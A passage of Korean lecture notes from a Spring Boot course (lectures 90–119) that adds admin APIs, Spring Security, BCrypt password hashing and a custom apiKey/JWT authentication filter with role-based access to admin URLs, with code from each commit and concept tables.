### 스프링 시큐리티가 말하는 인증/인가 (90강)

| 용어 | 뜻 |
|---|---|
| **인증** | 매 요청마다 인증정보가 유효한지 확인하고, **요청을 보낸 사람이 누구인지** 알아내는 것. "너 누구니?" |
| **인가** | 인증 이후, 그 사람이 **현재 URL(엔드포인트)에 접근할 권한**이 있는지 체크. "네 권한으로 거기 갈 수 있니?" |
| **로그인** | username, password를 보내서 **인증정보(apiKey, accessToken)를 받는 것**. 인증과는 완전히 다름 |

- 글 수정 때 "요청자가 작성자인가" 체크도 넓은 의미의 인가지만, **스프링 시큐리티가 말하는 인가는 아닙니다**.
- 시큐리티의 인가는 **엔드포인트 접근 권한**만 뜻합니다. 그래서 시큐리티만으로 모든 인가를 커버할 수는 없습니다.
- 시큐리티가 없으면 관리자 컨트롤러의 **모든 메서드마다** `getActor()` + `isAdmin()` 체크를 직접 써야 합니다.

---

## 91~92강: 내 정보 응답 간소화, 관리자용 회원 단건조회

### 커밋: 내 정보 조회 테스트 케이스 수정 (91강)

```java
// 전: RsData로 감싼 응답
.andExpect(jsonPath("$.resultCode").value("200-1"))
.andExpect(jsonPath("$.data.id").value(member.getId()))

// 후: DTO가 바로 응답 바디
.andExpect(jsonPath("$.id").value(member.getId()))
.andExpect(jsonPath("$.username").value(member.getUsername()))   // ★ username 추가
.andExpect(jsonPath("$.name").value(member.getName()));
```

### 커밋: 내 정보 조회 응답 간소화 및 username 추가 (91강)

`ApiV1MemberController`

```java
public MemberWithUsernameDto me() {                  // ★ RsData<MemberDto> → MemberWithUsernameDto
    Member actor = memberService.findById(rq.getActor().getId()).get();

    return new MemberWithUsernameDto(actor);          // ★ 조회는 성공/실패 메시지가 굳이 필요 없음
}
```

### 커밋: 관리자용 회원 단건조회 테스트 케이스 추가 (92강)

```java
@Test
@DisplayName("단건조회")
void t2() throws Exception {
    int id = 1;

    ResultActions resultActions = mvc.perform(get("/api/v1/adm/members/" + id));

    Member member = memberService.findById(id).get();

    resultActions
            .andExpect(handler().methodName("getItem"))
            .andExpect(status().isOk())
            .andExpect(jsonPath("$.id").value(member.getId()))
            .andExpect(jsonPath("$.username").value(member.getUsername()))
            ...;
}
```

### 커밋: 관리자용 회원 단건조회 API 구현 (92강)

```java
@GetMapping("/{id}")
@Transactional(readOnly = true)
public MemberWithUsernameDto getItem(
        @PathVariable int id
) {
    Member member = memberService.findById(id).get();

    return new MemberWithUsernameDto(member);
}
```

---

## 93~94강: 관리자 권한 체크, 관리자용 글 통계

### 커밋: 관리자 권한 체크 테스트 케이스 추가 (93강)

- 기존 t1, t2: `admin`의 apiKey를 헤더에 넣어서 요청 → 성공해야 함
- 새 t3, t4: `user1`로 요청 → **403**

```java
@Test
@DisplayName("다건조회, without permission")
void t3() throws Exception {
    Member actor = memberService.findByUsername("user1").get();     // ★ 일반 회원
    String actorApiKey = actor.getApiKey();

    ResultActions resultActions = mvc
            .perform(
                    get("/api/v1/adm/members")
                            .header("Authorization", "Bearer " + actorApiKey)
            );

    resultActions
            .andExpect(status().isForbidden())                       // ★ 403
            .andExpect(jsonPath("$.resultCode").value("403-1"))
            .andExpect(jsonPath("$.msg").value("권한이 없습니다."));
}
```

### 커밋: 관리자용 회원 API는 관리자만 사용하도록 제한 (93강)

`Member`

```java
public boolean isAdmin() {
    if ("system".equals(username)) return true;     // ★ username으로 관리자 판단 (임시)
    if ("admin".equals(username)) return true;

    return false;
}
```

`ApiV1AdmMemberController`

```java
private final Rq rq;

public List<MemberWithUsernameDto> getItems() {
    Member actor = rq.getActor();                    // ★ 인증

    if (!actor.isAdmin())                            // ★ 인가
        throw new ServiceException("403-1", "권한이 없습니다.");
    ...
}

public MemberWithUsernameDto getItem(@PathVariable int id) {
    Member actor = rq.getActor();                    // ★ 메서드마다 똑같은 3줄 반복

    if (!actor.isAdmin())
        throw new ServiceException("403-1", "권한이 없습니다.");
    ...
}
```

`isAdmin()`은 username만 보기 때문에 **토큰으로 만든 Member로도 판단 가능**합니다. DB를 안 봅니다.

### 커밋: 관리자용 게시물 통계 API 테스트 케이스 추가 (94강)

`ApiV1AdmPostController` (빈 껍데기) + `ApiV1AdmPostControllerTest`

```java
@Test
@DisplayName("count")
void t1() throws Exception {
    ResultActions resultActions = mvc.perform(get("/api/v1/adm/posts/count"));

    resultActions
            .andExpect(handler().methodName("count"))
            .andExpect(status().isOk())
            .andExpect(jsonPath("$.all").value(postService.count()));   // ★ 전체 글 수
}
```

### 커밋: 관리자용 게시물 통계 API 구현 (94강)

```java
public record AdmPostCountResBody(
        long all
) {
}

@GetMapping("/count")
@Transactional(readOnly = true)
public AdmPostCountResBody count() {
    return new AdmPostCountResBody(
            postService.count()
    );
}
```

### 커밋: 관리자용 게시물 통계 API에 관리자 권한 체크 추가 (94강)

```java
public AdmPostCountResBody count() {
    Member actor = rq.getActor();                    // ★ 또 같은 3줄
    if (!actor.isAdmin())
        throw new ServiceException("403-1", "권한이 없습니다.");
    ...
}
```

테스트에도 `admin`의 apiKey 헤더를 추가했습니다.

---

## 95~99강: 스프링 시큐리티 도입

### 95강: 입구컷은 초반에 할수록 좋다

- 관리자 체크 3줄이 메서드마다 반복됩니다. 관리자 API가 늘어날수록 계속 늘어납니다.
- 인증/인가를 **컨트롤러에 들어오기 전, 입구에서** 한 번에 끊어 버리면 이후 로직이 간결해집니다.
- 그 입구 역할을 하는 게 **스프링 시큐리티**입니다.

### 커밋: 스프링 시큐리티 의존성 추가 (96강)

`build.gradle.kts`

```kotlin
implementation("org.springframework.boot:spring-boot-starter-security")
testImplementation("org.springframework.boot:spring-boot-starter-security-test")
```

**추가만 하면 생기는 일 (96강)**

- 아무 설정이 없으면 시큐리티는 **디폴트 설정**으로 작동합니다.
- 자체 user 테이블과 로그인 폼을 가지고, **로그인 안 한 사람은 아무것도 못 하게** 막습니다.
- 우리 apiKey, JWT 인증을 **전혀 이해하지 못하고 독단적으로** 작동합니다. 그래서 기존 API가 다 막힙니다.

| 구분 | 직접 구현 (지금까지) | 스프링 시큐리티 (선언적) |
|---|---|---|
| 방식 | 코드에서 직접 | 설정, 어노테이션으로 선언 |
| 위치 | 각 컨트롤러의 if문 | 필터 기반, `@PreAuthorize` 등 |
| 변경 시 | 여러 곳 수정 | 설정만 수정 |
| 일관성 | 개발자마다 다름 | 프레임워크가 보장 |
| 학습 | 쉬움, 커지면 복잡 | 진입장벽 있음, 강력함 |

### 커밋: SecurityConfig 추가, 모든 요청 허용, h2-console 허용, csrf 비활성화 (97강)

`global/security/SecurityConfig` (새 파일)

```java
@Configuration
@RequiredArgsConstructor
public class SecurityConfig {
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) {
        http
                .authorizeHttpRequests(
                        auth -> auth
                                .requestMatchers("/favicon.ico").permitAll()
                                .requestMatchers("/h2-console/**").permitAll()
                                .requestMatchers("/**").permitAll()          // ★ 일단 전부 허용 (기존처럼 작동)
                                .anyRequest().authenticated()
                )
                .headers(
                        headers -> headers
                                .frameOptions(
                                        HeadersConfigurer.FrameOptionsConfig::sameOrigin   // ★ h2-console은 iframe을 씀
                                )
                )
                .csrf(AbstractHttpConfigurer::disable);                       // ★ REST API는 csrf 끔

        return http.build();
    }
}
```

### 98강: REST API에서 CSRF 방어를 안 해도 되는 이유, SameSite

| SameSite | 쿠키 전송 조건 | 보안 |
|---|---|---|
| None | 모든 상황 (크로스 사이트 포함) | 낮음, HTTPS 필수 |
| **Lax** (2020년 이후 기본값) | 같은 사이트 + 크로스 사이트의 GET(링크 이동 등) | 보통 |
| Strict | 완전히 같은 사이트만 | 높음 |

**CSRF에 안전하기 위한 전제**

- 상태를 바꾸는 요청(회원정보 변경, 글 작성/삭제)은 GET이 아니라 **POST, PUT, DELETE**로 만든다.
- **CORS**로 허용할 도메인, 메서드, 헤더를 엄격하게 관리한다.

**인증정보 저장 위치 고르기** (둘 다 CSRF에 안전)

| 상황 | 추천 |
|---|---|
| 프론트와 백의 도메인을 맞출 수 있음 (`www.slog.gg`, `api.slog.gg`) | **쿠키** (HttpOnly, SameSite=Lax) + fetch에 `credentials: "include"` |
| 그 외 | **localStorage** + `Authorization` 헤더 직접 첨부 |

`www.slog.gg`와 `api.slog.gg`는 쿠키 입장에서는 SameSite지만 Origin 기준으로는 Cross-Origin입니다. 그래서 `credentials: "include"`가 없으면 쿠키가 안 갑니다.

### 99강: 시큐리티가 잘 작동하는 미래 모습

```java
@GetMapping("/count")
public AdmPostCountResBody count() {
    // Member actor = rq.getActor();                              // ★ 제거될 예정
    // if (!actor.isAdmin())
    //     throw new ServiceException("403-1", "권한이 없습니다.");

    return new AdmPostCountResBody(postService.count());
}
```

| 지금 | 목표 |
|---|---|
| 요청 → **컨트롤러 실행** → 인증 → 인가 | 요청 → **시큐리티**(인증 → 인가) → 컨트롤러 실행 |

**시큐리티가 모르는 것들**

- DB (JPA, Member 엔티티, MemberRepository)
- JWT (accessToken)
- apiKey (리프레시 토큰)
- 우리가 두 토큰을 같이 쓴다는 것
- 우리가 `Authorization` 헤더와 쿠키를 **동시에** 허용한다는 것

그래서 이것들을 시큐리티에게 **우리가 알려줘야** 합니다.

---

## 100~103강: 필터와 시큐리티의 작동 방식

### 100강: 시큐리티는 액션 메서드 전에 작동한다

| 단계 | 비유 | 역할 |
|---|---|---|
| **필터** | 학교 정문 경비원 | 요청이 서버에 오자마자 가로채서 검사. **시큐리티의 인증/인가는 여기서** |
| 인터셉터 | 교실 앞 선생님 | 필터 다음 단계에서 한 번 더 확인 |
| 컨트롤러 | 교실 | 실제 일 |

권한이 없으면 액션 메서드는 **아예 실행되지 않고** 바로 거절(403 등)됩니다.

### 101강: 우리가 시큐리티에 맞춰야 한다

시큐리티는 보안을 위해 자기 스타일대로 움직입니다. 시큐리티를 우리 코드에 맞추는 게 아니라 **우리가 시큐리티 방식에 맞춰야** 합니다.

### 102강: 최종적으로 인증 여부를 판단하는 필터

- 시큐리티의 많은 필터 중 **`UsernamePasswordAuthenticationFilter`** 근처에서 "인증이 됐나"를 판단합니다.
- 그러니 **그 필터보다 먼저** 우리 필터가 작동해서, 우리 인증 방식(apiKey, JWT)을 **시큐리티가 이해하는 형태로 바꿔** 놓아야 합니다.

```
요청 → 시큐리티 → [우리 필터: apiKey/JWT를 시큐리티 형태로 변환] → 인증 → 인가 → 컨트롤러
```

### 103강: REST API에서 시큐리티 작업이 많은 이유

| | 타임리프 (전통 웹) | REST API + JWT |
|---|---|---|
| 로그인/인증 | 폼 로그인, 세션, 쿠키. 시큐리티가 **알아서** | 토큰을 헤더로. 시큐리티 기본 동작과 다름 |
| 우리가 할 일 | 거의 없음 | **커스텀 필터**, 인증 객체 변환 등 직접 |

---

## 104강: 비밀번호 암호화

### 커밋: PasswordEncoder로 비밀번호 암호화 (104강)

`SecurityConfig`

```java
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder();          // ★ 시큐리티가 제공하는 단방향 암호화
}
```

`MemberService`

```java
private final PasswordEncoder passwordEncoder;

public Member join(String username, String password, String nickname) {
    ...
    password = passwordEncoder.encode(password);      // ★ 저장 전에 암호화

    Member member = new Member(username, password, nickname);
    return memberRepository.save(member);
}

public void checkPassword(Member member, String password) {
    if (!passwordEncoder.matches(password, member.getPassword()))   // ★ 평문 vs 암호문 비교
        throw new ServiceException("401-1", "비밀번호가 일치하지 않습니다.");
}
```

`ApiV1MemberController.login`

```java
// 전
if (!member.getPassword().equals(reqBody.password()))
    throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");

// 후
memberService.checkPassword(member, reqBody.password());   // ★ 비교 방법은 서비스가 앎
```

**왜 암호화하나**

- 해킹당해도 비밀번호 원문이 털리지 않음
- 내부 직원(개발자)도 원문을 못 봄
- 법으로 정해져 있음

**왜 복호화가 불가능한 알고리즘인가**

- 암호화된 값을 가져가도 원래 비밀번호로 되돌릴 수 없습니다.
- 로그인할 때는 입력한 비밀번호를 **같은 방식으로 다시 암호화해서 비교**합니다. 되돌릴 필요가 없습니다.
- BCrypt는 같은 비밀번호도 매번 다른 값이 나옵니다(salt). 그래서 `equals`가 아니라 `matches`로 비교해야 합니다.

> 이전에 평문 비밀번호로 저장된 H2 DB 파일이 있으면 로그인이 실패합니다. **DB 파일을 지우고** 서버를 다시 켜서 샘플 회원을 새로 만드세요.

---

## 105~107강: 커스텀 필터 추가와 실험

### 커밋: CustomAuthenticationFilter 추가 (105강)

`global/security/CustomAuthenticationFilter` (새 파일)

```java
@Component
@RequiredArgsConstructor
public class CustomAuthenticationFilter extends OncePerRequestFilter {   // ★ 요청당 딱 1번 실행되는 필터
    @Override
    protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
        System.out.println("CustomAuthenticationFilter: Processing request for " + request.getRequestURI());

        filterChain.doFilter(request, response);     // ★ 다음 필터로 넘김
    }
}
```

### 커밋: 커스텀 필터가 UsernamePasswordAuthenticationFilter 전에 작동하도록 설정 (105강)

`SecurityConfig`

```java
private final CustomAuthenticationFilter customAuthenticationFilter;

...
        .csrf(AbstractHttpConfigurer::disable)
        .addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class);   // ★ 바로 전에
```

### 커밋: System.out.println 대신 logger.debug 사용 (105강)

```java
logger.debug("Processing request for " + request.getRequestURI());   // ★ 부모 클래스가 주는 logger
```

하지만 이대로는 **출력이 안 됩니다**. 로그 레벨이 맞지 않아서입니다.

### 커밋: com.back 패키지 로그 레벨을 DEBUG로 설정 (105강)

`application.yaml`

```yaml
logging:
  level:
    com.back: DEBUG          # ★ 우리 패키지 아래는 DEBUG부터 출력
```

### 106강: 로그 레벨

| 레벨 | 숫자 | 설명 |
|---|---|---|
| TRACE | 0 | 가장 상세 |
| DEBUG | 1 | 개발/디버깅용 |
| **INFO** | 2 | **스프링 부트 기본값** |
| WARN | 3 | 경고 |
| ERROR | 4 | 에러 |
| FATAL | 5 | 치명적 |

- 설정한 레벨 **이상**만 출력됩니다. 기본이 INFO라서 DEBUG 로그가 안 보였던 겁니다.
- 운영은 INFO 이상, 개발/테스트는 DEBUG로 낮추는 게 좋습니다.

### 커밋: 필터 실험 1: /api/ 요청 접근 금지 (107강)

```java
if (request.getRequestURI().startsWith("/api/")) {
    response.setStatus(HttpServletResponse.SC_NOT_FOUND);
    response.setContentType("application/json;charset=UTF-8");
    response.getWriter().write("{\"resultCode\": \"404-1\", \"msg\": \"메롱\"}");
    return;                                  // ★ doFilter를 안 부르면 컨트롤러까지 못 감
}

filterChain.doFilter(request, response);
```

필터에서 직접 응답을 쓰고 끝내면 **컨트롤러는 실행조차 안 됩니다**. 이게 "입구컷"입니다.

### 커밋: 필터 실험 2: filterChain.doFilter 주석 처리 (107강)

```java
// filterChain.doFilter(request, response);   // ★ 다음으로 안 넘기면?
```

응답을 아무것도 안 쓰고 다음으로도 안 넘기면, **빈 응답**이 나가고 요청이 그대로 끝납니다. `doFilter`가 "통과"의 의미입니다.

### 커밋: 필터 실험 원상복구 (107강)

```java
filterChain.doFilter(request, response);
```

---

## 108~109강: 필터에서 인증정보 얻기, 순환참조

### 커밋: 필터에서 인증 불필요 요청은 패스, apiKey와 accessToken 얻기 (108강)

`Rq`: 필터에서 쓰도록 `getHeader`, `getCookieValue`를 `private` → `public`

`CustomAuthenticationFilter`

```java
private final Rq rq;

@Override
protected void doFilterInternal(...) {
    // API 요청이 아니라면 패스
    if (!request.getRequestURI().startsWith("/api/")) {          // ★ h2-console, swagger 등
        filterChain.doFilter(request, response);
        return;
    }

    // 인증, 인가가 필요없는 API 요청이라면 패스
    if (List.of("/api/v1/members/login", "/api/v1/members/logout", "/api/v1/members/join").contains(request.getRequestURI())) {
        filterChain.doFilter(request, response);
        return;
    }

    String apiKey;
    String accessToken;

    String headerAuthorization = rq.getHeader("Authorization", "");      // ★ Rq.getActor와 같은 로직

    if (!headerAuthorization.isBlank()) {
        if (!headerAuthorization.startsWith("Bearer "))
            throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

        String[] headerAuthorizationBits = headerAuthorization.split(" ", 3);

        apiKey = headerAuthorizationBits[1];
        accessToken = headerAuthorizationBits.length == 3 ? headerAuthorizationBits[2] : "";
    } else {
        apiKey = rq.getCookieValue("apiKey", "");
        accessToken = rq.getCookieValue("accessToken", "");
    }

    logger.debug("apiKey : " + apiKey);
    logger.debug("accessToken : " + accessToken);

    filterChain.doFilter(request, response);
}
```

이 상태로 서버를 켜면 **순환참조 오류**로 서버가 안 뜹니다.

### 커밋: 순환참조로 인한 스프링 빈 생성 문제 해결 (108강)

`PasswordEncoder` 빈을 `SecurityConfig`에서 `AppConfig`로 옮깁니다.

```java
// AppConfig
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder();
}
```

### 109강: 순환참조 오류 해설

```
┌─────┐
|  customAuthenticationFilter
↑     ↓
|  rq
↑     ↓
|  memberService
↑     ↓
|  securityConfig
└─────┘
```

| 순서 | 만들려는 빈 | 필요한 빈 |
|---|---|---|
| 1 | `customAuthenticationFilter` | `rq` |
| 2 | `rq` | `memberService` |
| 3 | `memberService` | `passwordEncoder` → 그걸 만드는 `securityConfig` |
| 4 | `securityConfig` | `customAuthenticationFilter` ← **1번으로 돌아옴** |

- 서로 꼬리를 물어서 스프링이 누구부터 만들지 정할 수 없습니다.
- `passwordEncoder`를 `AppConfig`로 옮기면 3번에서 `securityConfig`가 필요 없어져서 고리가 끊깁니다.

---

## 110~112강: 필터에서 인증하고 입구컷

### 커밋: CustomAuthenticationFilter가 로그인 안 한 요청도 허용 (110강)

```java
boolean isApiKeyExists = !apiKey.isBlank();
boolean isAccessTokenExists = !accessToken.isBlank();

if (!isApiKeyExists && !isAccessTokenExists) {     // ★ 인증정보가 아예 없으면
    filterChain.doFilter(request, response);       // ★ 막지 않고 통과
    return;
}
```

- 글 목록 보기처럼 **로그인 안 한 사람도 쓸 수 있는 기능**이 있습니다.
- 이 필터는 **"신분증 확인만"** 합니다. 입장 여부는 다른 경비원(시큐리티 설정, `@PreAuthorize` 등)이 결정합니다.

### 커밋: accessToken이나 apiKey가 있으면 필터에서 인증 수행 (111강)

`Rq.setHeader`를 `public`으로 열고, `Rq.getActor`의 인증 로직을 필터에 그대로 옮깁니다.

```java
private final MemberService memberService;

...
Member member = null;
boolean isAccessTokenValid = false;

if (isAccessTokenExists) {
    Map<String, Object> payload = memberService.payload(accessToken);

    if (payload != null) {
        int id = (int) payload.get("id");
        String username = (String) payload.get("username");
        String name = (String) payload.get("name");
        member = new Member(id, username, name);     // ★ DB 없이

        isAccessTokenValid = true;
    }
}

if (member == null) {
    member = memberService
            .findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
}

if (isAccessTokenExists && !isAccessTokenValid) {    // ★ 재발급도 필터에서
    String actorAccessToken = memberService.genAccessToken(member);

    rq.setCookie("accessToken", actorAccessToken);
    rq.setHeader("Authorization", actorAccessToken);
}

filterChain.doFilter(request, response);
```

- 지금은 `Rq.getActor`와 **중복**입니다. 인증은 요청당 **필터에서 딱 1번**만 하면 되니, 나중에 `getActor`의 로직은 제거됩니다.
- 이 시점에 **t11 테스트가 실패**합니다. 필터에서 던진 `ServiceException`은 `@RestControllerAdvice`가 못 잡기 때문입니다. 전역 예외 처리기는 **컨트롤러 안에서** 난 예외만 처리합니다.

### 커밋: apiKey가 유효하지 않으면 필터에서 입구컷 및 예외 응답 처리 (112강)

`CustomAuthenticationFilter`

```java
@Override
protected void doFilterInternal(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
    logger.debug("Processing request for " + request.getRequestURI());

    try {
        work(request, response, filterChain);             // ★ 기존 로직은 work()로 분리
    } catch (ServiceException e) {                        // ★ 필터에서는 예외 처리를 직접
        RsData<Void> rsData = e.getRsData();
        response.setContentType("application/json");
        response.setStatus(rsData.statusCode());
        response.getWriter().write("""
                {
                    "resultCode": "%s",
                    "msg": "%s"
                }
                """.formatted(rsData.resultCode(), rsData.msg()));
    }
}

private void work(HttpServletRequest request, HttpServletResponse response, FilterChain filterChain) throws ServletException, IOException {
    ... // 108~111강 로직
}
```

`ApiV1PostControllerTest.t11` (잘못된 apiKey로 글 쓰기)

```java
.header("Authorization", "Bearer wrong-api-key")
...
resultActions
        // .andExpect(handler().handlerType(ApiV1PostController.class))   // ★ 삭제: 컨트롤러까지 안 감
        // .andExpect(handler().methodName("write"))
        .andExpect(status().isUnauthorized())
        .andExpect(jsonPath("$.resultCode").value("401-3"))
        .andExpect(jsonPath("$.msg").value("API 키가 유효하지 않습니다."));
```

- apiKey가 틀리면 **컨트롤러에 들어가기 전에** 필터에서 끊깁니다. 그래서 테스트에서 "어떤 컨트롤러가 처리했나" 검증을 지웠습니다.
- 응답 JSON 모양(`resultCode`, `msg`)은 기존 전역 예외 처리기와 똑같이 맞춰서, 클라이언트 입장에서는 차이가 없습니다.

---

## 90~112강 정리

| 문제 | 해결 |
|---|---|
| 관리자 API가 필요하다 | 90~94강: `/api/v1/adm/members`, `/api/v1/adm/posts/count` |
| 공개용 DTO에 username을 넣으면 안 됨 | 90강: 관리자, 본인용 `MemberWithUsernameDto` |
| 메서드마다 `getActor` + `isAdmin` 3줄 반복 | 95~97강: **스프링 시큐리티** 도입 (지금은 전부 permitAll) |
| 비밀번호가 평문으로 저장됨 | 104강: `BCryptPasswordEncoder`, `encode` / `matches` |
| 시큐리티는 apiKey, JWT를 모른다 | 105강: `UsernamePasswordAuthenticationFilter` 전에 **커스텀 필터** |
| 디버그 로그가 안 보임 | 105~106강: `logging.level.com.back: DEBUG` |
| 필터 → rq → memberService → securityConfig → 필터 | 108~109강: `PasswordEncoder`를 `AppConfig`로 |
| 로그인 안 한 요청까지 막으면 안 됨 | 110강: 인증정보가 없으면 그냥 통과 |
| 인증을 필터에서 1번만 | 111강: `getActor` 로직을 필터로 (지금은 중복) |
| 필터 예외는 `@RestControllerAdvice`가 못 잡음 | 112강: 필터에서 `try-catch`로 JSON 응답 직접 작성 |

**요청 흐름 (112강 시점)**

```
요청
 → CustomAuthenticationFilter
     ├ /api/ 아님, login/logout/join → 통과
     ├ apiKey도 accessToken도 없음 → 통과 (비로그인)
     ├ accessToken 유효 → new Member (DB 0번) → 통과
     ├ accessToken 무효 + apiKey 맞음 → DB 조회 + 새 토큰 발급 → 통과
     └ apiKey 틀림 → 401-3 JSON 응답 (입구컷, 컨트롤러 안 감)
 → 시큐리티 인가 (지금은 /** 전부 permitAll)
 → 컨트롤러 (아직 rq.getActor()로 한 번 더 인증, isAdmin 체크도 컨트롤러에서)
```

**112강 시점에 남은 숙제**

1. 필터에서 인증한 결과를 **시큐리티에게 알려주지 않음** → 시큐리티가 이해하는 인증 객체로 등록해야 함
2. `Rq.getActor`와 필터의 인증 로직이 **중복**
3. 관리자 체크가 아직 컨트롤러 if문 → 시큐리티 설정(인가)으로 옮겨야 함

---

## 113강: 커스텀 필터를 먼저 작동시키는 이유

코드 변경 없는 개념 강의입니다. 105강에서 `addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)`로 등록한 이유입니다.

**시큐리티 기본 작동 방식**

```
사용자 요청
 → UsernamePasswordAuthenticationFilter : 인증   ← 우리 방식(apiKey, accessToken)을 모름
 → FilterSecurityInterceptor : 인가
 → 컨트롤러 액션 메서드
```

**우리가 원하는 작동 방식**

```
사용자 요청
 → CustomAuthenticationFilter (추가)             ← 우리 방식으로 먼저 인증
                                                    → 시큐리티가 이해하는 방식으로 변환해서 저장 (114강)
 → UsernamePasswordAuthenticationFilter : 인증  ← 이미 인증됐으면 패스
 → FilterSecurityInterceptor : 인가
 → 컨트롤러 액션 메서드
```

- `UsernamePasswordAuthenticationFilter`는 우리 입장에서는 **작동하지 않아야 하는** 필터입니다.
- 그래서 그 **앞에** 우리 필터를 끼워 넣고, 거기서 인증을 끝내 버립니다.

---

## 114강: 인증 성공 사실을 시큐리티에게 알리기

### 커밋: 필터에서 인증 성공 시 SecurityContext에 인증 정보 등록 (114강)

`CustomAuthenticationFilter.work()` 맨 끝

```java
if (isAccessTokenExists && !isAccessTokenValid) {
    ...
    rq.setHeader("Authorization", actorAccessToken);
}

UserDetails user = new User(                         // ★ 시큐리티가 아는 사용자 객체
        member.getUsername(),
        "",                                          // ★ 비밀번호는 필요 없음
        List.of()                                    // ★ 권한 목록 (아직 없음)
);

Authentication authentication = new UsernamePasswordAuthenticationToken(
        user,
        user.getPassword(),
        user.getAuthorities()
);

// 이 시점 이후부터는 시큐리티가 이 요청을 인증된 사용자의 요청이다.
SecurityContextHolder                                // ★ 시큐리티에게 "이 사람 인증됨" 등록
        .getContext()
        .setAuthentication(authentication);

filterChain.doFilter(request, response);
```

**왜 필요한가**

- 시큐리티는 우리 `Member`를 **모릅니다**.
- 우리 방식으로 인증에 성공해도 시큐리티는 그 사실을 모르니, **수동으로 알려줘야** 합니다.
- 처음부터 시큐리티 방식(폼 로그인 등)으로 로그인했다면 이 과정은 필요 없습니다.

**SecurityContext란?**

| 단계 | 하는 일 |
|---|---|
| 요청이 들어옴 | 누가 보냈는지 아직 모름 |
| 인증 (우리 필터) | 신분증(apiKey, 토큰)을 확인하고 "이 사람은 user1" 이라고 **기록** |
| 인가 (시큐리티) | 기록된 정보를 보고 "이 URL에 들어가도 되나" 판단 |
| 요청이 끝남 | 깨끗하게 비워짐. 다음 요청은 처음부터 다시 |

- 한마디로 **"요청이 들어와서 나갈 때까지, 이 요청의 주인이 누구인지 기억하는 임시 메모장"**입니다.
- 요청마다 따로 관리돼서 여러 명이 동시에 요청해도 섞이지 않습니다.

---

## 115~117강: SecurityUser, 시큐리티가 말하는 인증과 인가

### 커밋: 시큐리티 User를 확장한 SecurityUser 추가 (115강)

시큐리티 기본 `User`에는 `username`, `password`, `authorities`만 있고 **id, name을 넣을 곳이 없습니다**. 그래서 상속해서 만듭니다.

`global/security/SecurityUser.java` (신규)

```java
@Getter
public class SecurityUser extends User {             // ★ 시큐리티 User 상속
    private final int id;                            // ★ 추가
    private final String name;                       // ★ 추가

    public SecurityUser(
            int id,
            String username,
            String name,
            Collection<? extends GrantedAuthority> authorities
    ) {
        super(username, "", authorities); // 우리의 시나리오(REST API)에서는 이 객체의 비밀번호 필드를 활용할 일이 없다.
        this.id = id;
        this.name = name;
    }
}
```

`CustomAuthenticationFilter`

```java
UserDetails user = new SecurityUser(                 // ★ User → SecurityUser
        member.getId(),                              // ★
        member.getUsername(),
        member.getName(),                            // ★ "" 자리에 name
        List.of()
);
```

### 116강: 비밀번호 없이 어떻게 인증하지? (개념)

`SecurityUser`에 비밀번호를 `""`로 넣는 걸 보고 "시큐리티가 어떻게 인증하지?"라고 생각할 수 있는데, **오해**입니다.

- 인증(신원 확인)은 **시큐리티가 하지 않습니다.** 우리가 우리 방식(apiKey, JWT)으로 합니다.
- 위의 `user` 객체는 인증하려고 만든 게 아니라, **이미 인증된 `Member`를 시큐리티가 이해하는 모양으로 바꾼 것**뿐입니다.
- 다만 **인가는 시큐리티 방식을 따릅니다.**
- 즉 JWT 방식에서는 시큐리티의 인증/인가 기능 중 **인가만** 씁니다.

### 117강: 시큐리티가 말하는 인증과 인가 (개념)

| 용어 | 의미 | 비유 |
|---|---|---|
| 인증 | 매 요청마다 인증정보가 유효한지 확인하고, 요청자가 **누구인지** 확인 | "너 누구니?" |
| 인가 | 인증된 사용자가 **현재 URL에 접근할 권한**이 있는지 체크 | "네 권한으로 거기 갈 수 있나 볼게" |
| 로그인 | username, password를 보내서 **인증정보를 받는** 행위 | 신분증 발급 |

- **인증과 로그인은 완전히 다릅니다.** 로그인은 한 번, 인증은 요청마다 합니다.
- "글 수정 시 작성자인지 체크"도 넓게는 인가지만, **스프링 시큐리티가 말하는 인가는 오직 URL 접근 권한 체크**입니다. 작성자 체크는 계속 엔티티(`checkActorCanModify` 등)에서 합니다.

---

## 118~119강: 관리자 권한을 시큐리티로

### 커밋: 관리자 회원에게 ROLE_ADMIN 권한 부여 (118강)

시큐리티가 인가를 하려면 요청자가 관리자인지 알아야 합니다.

```java
Collection<? extends GrantedAuthority> authorities = member.isAdmin() ?        // ★
        List.of(new SimpleGrantedAuthority("ROLE_ADMIN")) : List.of();         // ★ 관리자면 ROLE_ADMIN

UserDetails user = new SecurityUser(
        member.getId(),
        member.getUsername(),
        member.getName(),
        authorities                                  // ★ List.of() → authorities
);
```

### 커밋: 시큐리티에서 /api/*/adm/** 요청은 관리자만 허용 (119강)

`SecurityConfig`

```java
auth -> auth
        .requestMatchers("/favicon.ico").permitAll()
        .requestMatchers("/h2-console/**").permitAll()
        .requestMatchers("/api/*/adm/**").hasRole("ADMIN")   // ★ 이 줄과 아래 줄 순서가 바뀌면 이야기가 다르다
        .requestMatchers("/**").permitAll()
        .anyRequest().authenticated()
```

- `hasRole("ADMIN")`은 권한 목록에 `ROLE_ADMIN`이 있는지 봅니다. `ROLE_` 접두어는 자동으로 붙습니다.
- **위에 있는 규칙이 우선**입니다. `/**` permitAll이 위로 가면 관리자 규칙은 영원히 적용되지 않습니다.

**`*` 와 `**`**

| 패턴 | 의미 | 예 |
|---|---|---|
| `*` | **한 칸만** 아무거나 | `/api/*/adm` → `/api/v1/adm`, `/api/v2/adm` |
| `**` | **여러 칸** 아무거나 다 | `/api/v1/adm/**` → `/api/v1/adm/members`, `/api/v1/adm/posts/1` |

`/api/*/adm/**`는 `/api/v1/adm/members`, `/api/v2/adm/posts/1`은 해당되지만 `/api/adm/...`처럼 가운데 한 칸이 빠지면 해당되지 않습니다.

### 커밋: 인증/인가 실패 응답을 JSON으로 커스터마이즈 및 테스트 수정 (119강)

